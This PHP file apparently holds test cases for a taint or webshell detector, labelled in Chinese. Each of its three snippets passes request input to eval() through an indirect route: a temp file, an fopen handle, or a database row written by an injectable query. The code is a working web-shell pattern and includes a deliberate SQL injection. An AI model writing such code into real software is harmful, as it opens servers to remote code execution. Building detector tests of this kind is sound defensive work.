<?php
// 文件写入再读出：路径精确匹配
file_put_contents('/tmp/cmd.txt', $_GET['x']);
eval(file_get_contents('/tmp/cmd.txt'));

// fopen 句柄写入再读出
$fh = fopen('/tmp/log.txt', 'w');
fwrite($fh, $_POST['c']);
fclose($fh);
eval(file_get_contents('/tmp/log.txt'));

// SQL 注入写入，另一条查询读出再 eval
mysqli_query($c, "INSERT INTO t (cmd) VALUES ('".$_GET['x']."')");
$r = mysqli_query($c, "SELECT cmd FROM t");
$row = mysqli_fetch_assoc($r);
eval($row['cmd']);
